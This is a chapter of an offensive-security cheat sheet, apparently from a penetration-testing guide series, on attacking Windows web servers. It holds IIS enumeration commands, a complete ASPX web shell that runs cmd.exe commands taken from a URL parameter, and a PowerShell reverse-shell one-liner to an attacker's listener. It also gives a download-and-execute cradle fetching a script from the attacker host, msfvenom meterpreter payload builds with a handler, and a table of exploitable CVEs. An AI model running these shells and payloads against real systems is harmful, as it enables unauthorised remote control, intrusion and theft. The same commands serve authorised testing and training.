[◀ Prev: SMB & Active Directory Attacks](04-smb-and-ad-attacks.md) · [🏠 Index](README.md) · [Next: Initial Access — Foothold ▶](06-initial-access.md)

---

# 05 · Web Application Attacks on Windows

## 5.1 IIS Web Server Enumeration

```bash
# IIS version detection
curl -I http://$TARGET
# X-Powered-By: ASP.NET, X-AspNet-Version, Server: Microsoft-IIS/10.0

# IIS-specific path fuzzing
ffuf -u http://$TARGET/FUZZ -w /usr/share/seclists/Discovery/Web-Content/IIS.fuzz.txt
gobuster dir -u http://$TARGET -w /usr/share/seclists/Discovery/Web-Content/common.txt
-x asp,aspx,ashx,asmx,config,txt,bak

# IIS shortname enumeration (8.3 filename vulnerability)
python3 iis-shortname-scanner.py http://$TARGET/

# Check for WebDAV
davtest -url http://$TARGET
cadaver http://$TARGET

# Common IIS paths
curl http://$TARGET/iisstart.htm
curl http://$TARGET/web.config
curl http://$TARGET/Web.config
curl http://$TARGET/aspnet_client/
```

## 5.2 ASP.NET / ASPX Web Shell Upload

```bash
# ASPX web shell payload
<%@ Page Language='C#' Debug='true' Trace='false' %>
<%@ Import Namespace='System.Diagnostics' %>
<%@ Import Namespace='System.IO' %>
<script Language='c#' runat='server'>
void Page_Load(object sender, EventArgs e) {
    string cmd = Request["cmd"];
    if (!string.IsNullOrEmpty(cmd)) {
        var process = new Process();
        process.StartInfo.FileName = "cmd.exe";
        process.StartInfo.Arguments = "/c " + cmd;
        process.StartInfo.UseShellExecute = false;
        process.StartInfo.RedirectStandardOutput = true;
        process.Start();
        Response.Write(process.StandardOutput.ReadToEnd());
    }
}
</script>

# Access: http://TARGET/shell.aspx?cmd=whoami
```

## 5.3 Windows Reverse Shells from Web

### PowerShell Reverse Shell

```bash
# PowerShell reverse shell — URL-encode this for web delivery
powershell -NoP -NonI -W Hidden -Exec Bypass -c "$client=New-Object
System.Net.Sockets.TCPClient('LHOST',LPORT);$stream=$client.GetStream();[byte[]]$bytes=0..6553
5|%{0};while(($i=$stream.Read($bytes,0,$bytes.Length))-ne 0){$data=(New-Object -TypeName
System.Text.ASCIIEncoding).GetString($bytes,0,$i);$sendback=(iex $data 2>&1|Out-
String);$sb2=$sendback+'PS '+(pwd).Path+'>
';$sb=([text.encoding]::ASCII).GetBytes($sb2);$stream.Write($sb,0,$sb.Length);$stream.Flush()}
;$client.Close()"

# Base64-encoded PowerShell for cleaner delivery
# On Kali — generate the encoded payload:
# payload='IEX(New-Object Net.WebClient).DownloadString("http://LHOST/shell.ps1")'
# echo -n $payload | iconv -t utf-16le | base64 -w0
# Then: powershell -enc BASE64STRING

msfvenom Windows Payloads
# Windows x64 meterpreter
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=$LHOST LPORT=4444 -f exe -o
shells/shell.exe

# Windows ASPX shell
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=$LHOST LPORT=4444 -f aspx -o
shells/shell.aspx

# PowerShell script payload

msfvenom -p cmd/windows/reverse_powershell LHOST=$LHOST LPORT=4444 -f raw -o
shells/shell.ps1

# Staged payload (requires handler)
msfvenom -p windows/x64/shell/reverse_tcp LHOST=$LHOST LPORT=4444 -f exe -o
shells/staged.exe

# Start multi/handler listener
msfconsole -q -x 'use exploit/multi/handler; set PAYLOAD
windows/x64/meterpreter/reverse_tcp; set LHOST tun0; set LPORT 4444; set ExitOnSession
false; run -j'
```

## 5.4 Common Windows Web CVEs

| CVE | Target | Attack Type | Tool |
| --- | --- | --- | --- |
| CVE-2021- | Apache 2.4.49-50 on | Path traversal + RCE | curl PoC |
| 41773/42013 | Windows |  |  |
| CVE-2019-0708 BlueKeep | RDP Windows 7/2008 | Pre-auth RCE | Metasploit |
| MS17-010 EternalBlue | SMB Windows 7/2008 | Unauthenticated RCE | Metasploit / manual |
| CVE-2020-0688 | Exchange (EWS) 2010- 2019 | SYSTEM RCE via ViewState | ysoserial.net |
| CVE-2021-34527 PrintNightmare | Windows Print Spooler | Privesc + RCE | Cube0x0 PoC |
| CVE-2020-1472 | NetLogon Windows DC | Auth bypass -> | impacket |
| Zerologon |  | SYSTEM |  |
| CVE-2022-26134 | Confluence Server | OGNL injection RCE | curl PoC |
| Tomcat PUT (CVE- 2017-12617) | Tomcat on Windows IIS | JSP upload -> RCE | curl / Metasploit |
| CVE-2019-1388 UAC bypass | Windows UAC dialog | Local privesc | GUI exploit |

---

[◀ Prev: SMB & Active Directory Attacks](04-smb-and-ad-attacks.md) · [🏠 Index](README.md) · [Next: Initial Access — Foothold ▶](06-initial-access.md)
